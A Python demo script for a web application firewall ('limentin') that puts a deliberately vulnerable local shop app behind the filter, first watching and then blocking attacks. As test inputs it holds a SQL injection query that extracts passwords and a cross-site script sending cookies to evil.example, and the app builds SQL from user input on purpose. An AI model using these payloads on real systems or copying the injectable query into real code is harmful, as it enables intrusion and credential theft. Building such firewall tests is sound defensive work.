"""Step 13: an application with a hole gets a filter in front of it. First the filter only watches,
people see what it would refuse by mistake, and then it refuses attacks.

Usage: python3 demos/step_13.py
"""

from __future__ import annotations

import hashlib
import html
import http.client
import json
import re
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.parse
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

ENGINE = Path(__file__).resolve().parent.parent
PROGRAM = ENGINE / "target/release/limentin"
WEB, APP = 18473, 18474

CONFIG = """\
[admin]
socket = "{folder}/admin.sock"

[[virtual_servers]]
name = "shop"
listen = "127.0.0.1:18473"
rules = [
  {{ when = "path starts_with '/api/'", filter = "api" }},
  {{ when = "not path starts_with '/api/'", filter = "web" }},
  {{ when = "path starts_with '/prices'", bots = "programs" }},
]
routes = [{{ path = "/", pool = "app" }}]

[[pools]]
name = "app"
servers = ["127.0.0.1:18474"]

[[filters]]
name = "web"
mode = "{mode}"
body_kb = 64
answers = {{}}
log = "{folder}/found"
except = [{exceptions}]

[[filters]]
name = "api"
mode = "block"
api = {{ file = "{folder}/api.json", below = "/api" }}

[[bots]]
name = "programs"
known = [{{ name = "finder", agent = "Finder/", networks = ["192.0.2.0/24"] }}]
"""
API = {
    "openapi": "3.1.0",
    "info": {"title": "Shop", "version": "1"},
    "paths": {
        "/orders": {
            "post": {
                "requestBody": {
                    "required": True,
                    "content": {
                        "application/json": {
                            "schema": {
                                "type": "object",
                                "required": ["shoe", "count"],
                                "additionalProperties": False,
                                "properties": {
                                    "shoe": {"type": "string", "maxLength": 20},
                                    "count": {"type": "integer", "minimum": 1, "maximum": 9},
                                },
                            }
                        }
                    },
                },
                "responses": {},
            }
        }
    },
}
ATTACK = "/search?q=" + urllib.parse.quote("' UNION SELECT name || ' has ' || password FROM people --")
SCRIPT = "<script>document.location='https://evil.example/?'+document.cookie</script>"
# Somebody writes about a database. It looks like an attack on one, and isn't.
QUESTION = "My query says: 1' or '1'='1 and I don't understand it"


class App(BaseHTTPRequestHandler):
    """It puts words of visitors into SQL and into pages, as nobody should."""

    protocol_version = "HTTP/1.1"
    data = sqlite3.connect(":memory:", check_same_thread=False)
    lock = threading.Lock()

    def tell(self, status: int, text: str) -> None:
        body = text.encode()
        self.send_response(status)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self) -> None:
        words = dict(urllib.parse.parse_qsl(self.path.partition("?")[2]))
        if self.path.startswith("/broken"):
            return self.tell(500, "You have an error in your SQL syntax; check the manual that corresponds "
                             "to your MySQL server version for the right syntax to use near 'x' at line 1")
        with self.lock:
            try:
                found = self.data.execute(f"SELECT name FROM shoes WHERE name LIKE '%{words.get('q', '')}%'")
                return self.tell(200, ", ".join(row[0] for row in found))
            except sqlite3.Error as error:
                return self.tell(500, str(error))

    def do_POST(self) -> None:
        body = self.rfile.read(int(self.headers["Content-Length"])).decode()
        self.tell(200, "thanks for " + dict(urllib.parse.parse_qsl(body)).get("text", body)[:300])

    def log_message(self, *_: object) -> None:
        pass


def ask(path: str, body: str | None = None, kind: str = "application/x-www-form-urlencoded",
        **headers: str) -> tuple[int, str]:
    connection = http.client.HTTPConnection("127.0.0.1", WEB, timeout=20)
    sent = {"Host": "shop.example.com", "User-Agent": "Mozilla/5.0", "Accept": "text/html"}
    sent |= {name.replace("_", "-"): value for name, value in headers.items()}
    if body is not None:
        sent["Content-Type"] = kind
    connection.request("GET" if body is None else "POST", path, body, sent)
    answer = connection.getresponse()
    text = answer.read().decode()
    connection.close()
    return answer.status, text


def form(text: str) -> str:
    return urllib.parse.urlencode({"name": "Kim", "text": text})


class Demo:
    def __init__(self, folder: Path) -> None:
        self.folder, self.good = folder, True
        (folder / "api.json").write_text(json.dumps(API))
        self.write("watch", "")

    def write(self, mode: str, exceptions: str) -> None:
        text = CONFIG.format(folder=self.folder, mode=mode, exceptions=exceptions)
        (self.folder / "limentin.toml").write_text(text)

    def say(self, what: str, got: object, wanted: object) -> None:
        is_good = got == wanted
        self.good &= is_good
        print(f"  {what}: {got}" + ("" if is_good else f"   WRONG, should be {wanted}"))

    def run(self, *words: str) -> str:
        done = subprocess.run([PROGRAM, *words], capture_output=True, text=True)
        if done.returncode:
            sys.exit(f"{words}: {done.stderr}")
        return done.stdout

    def watch(self) -> None:
        print("The filter only watches")
        self.say("a search", ask("/search?q=boot"), (200, "red boot"))
        self.say("an attack that steals a password", "Kim has hunter2" in ask(ATTACK)[1], True)
        self.say("a question about SQL", ask("/questions", form(QUESTION))[0], 200)
        ask("/login", urllib.parse.urlencode({"name": "Kim", "password": "1' or '1'='1 my secret"}))
        found = json.loads(self.run("found", str(self.folder / "admin.sock"), "web", "--json"))
        print("  what it would have refused, from `limentin found`:")
        for path in sorted({one["path"] for one in found}):
            rules = [one for one in found if one["path"] == path]
            print(f"    {path}: {rules[0]['reason']}, in {rules[0]['place']}, {len(rules)} rules")
        log = (self.folder / "found").read_text()
        self.say("whether the password of the login is in the log", "my secret" in log, False)
        mistakes = [one["exception"] for one in found if one["path"] == "/questions"]
        self.say("whether there are exceptions to copy for the question", bool(mistakes), True)
        self.write("block", ", ".join(mistakes))
        self.run("reload", str(self.folder / "admin.sock"))

    def block(self) -> None:
        print("\nIt refuses, with the exceptions for the questions")
        self.say("the question about SQL", ask("/questions", form(QUESTION))[0], 200)
        self.say("a search", ask("/search?q=boot"), (200, "red boot"))
        status, text = ask(ATTACK)
        self.say("the attack", status, 403)
        print(f"    {text.strip()}")
        words = urllib.parse.unquote(ATTACK.partition("=")[2])
        self.say("the same in a form", ask("/comments", form(words))[0], 403)
        self.say("a script in a comment", ask("/comments", form(SCRIPT))[0], 403)
        self.say("a script in a question, where only SQL is fine", ask("/questions", form(SCRIPT))[0], 403)
        self.say("a comment that is longer than 64 KB", ask("/comments", form("word " * 20_000))[0], 413)
        status, text = ask("/broken")
        self.say("an error page that shows its database", (status, "SQL" in text), (502, False))
        explained = self.run("explain", str(self.folder / "admin.sock"), f"http://shop.example.com{ATTACK}")
        why = [line for line in explained.splitlines() if "rule 9" in line]
        self.say("whether `limentin explain` says why", bool(why), True)
        print(f"    {why[0].strip()}" if why else explained)

    def api(self) -> None:
        print("\nThe API only takes what its description says")
        for what, path, order, wanted in [
            ("an order", "/api/orders", {"shoe": "boot", "count": 2}, 200),
            ("1,000 of them", "/api/orders", {"shoe": "boot", "count": 1000}, 400),
            ("one with a price of its own", "/api/orders", {"shoe": "boot", "count": 2, "price": 0}, 400),
            ("an address that nobody described", "/api/debug", {}, 404),
        ]:
            self.say(what, ask(path, json.dumps(order), "application/json")[0], wanted)

    def bots(self) -> None:
        print("\nPrograms that collect prices")
        self.say("a script", ask("/prices?q=", User_Agent="python", Accept="*/*")[0], 403)
        self.say("one that says it is a search engine", ask("/prices?q=", User_Agent="Finder/2")[0], 403)
        status, page = ask("/prices?q=")
        riddle = re.search(r'firstWord\("([^"]+):"', page)
        until = re.search(r'document.cookie = "visit=(\d+)\.', page)
        start, number = time.time(), 0
        while int.from_bytes(hashlib.sha256(f"{html.unescape(riddle[1])}:{number}".encode()).digest()[:2]):
            number += 1
        print(f"  a browser gets a page with a riddle ({status}), solved here after {number:,} attempts "
              f"in {time.time() - start:.1f} s")
        cookie = f"visit={until[1]}.{number}"
        self.say("with the answer", ask("/prices?q=", Cookie=cookie), (200, "red boot, blue sandal"))


def main() -> None:
    if not PROGRAM.exists():
        sys.exit("first: cargo build --release")
    App.data.executescript("""
      CREATE TABLE shoes (name); INSERT INTO shoes VALUES ('red boot'), ('blue sandal');
      CREATE TABLE people (name, password); INSERT INTO people VALUES ('Kim', 'hunter2');
    """)
    with tempfile.TemporaryDirectory() as name:
        folder = Path(name)
        server = ThreadingHTTPServer(("127.0.0.1", APP), App)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        demo = Demo(folder)
        run = [PROGRAM, "run", folder / "limentin.toml"]
        gateway = subprocess.Popen(run, stderr=(folder / "log").open("w"))
        try:
            for _ in range(200):
                time.sleep(0.05)
                try:
                    ask("/search?q=")
                    break
                except OSError:
                    pass
            else:
                sys.exit((folder / "log").read_text())
            demo.watch()
            demo.block()
            demo.api()
            demo.bots()
        finally:
            gateway.terminate()
            gateway.wait()
        if not demo.good:
            print((folder / "log").read_text())
            sys.exit("something is WRONG")
        print("\nPassed.")


if __name__ == "__main__":
    main()
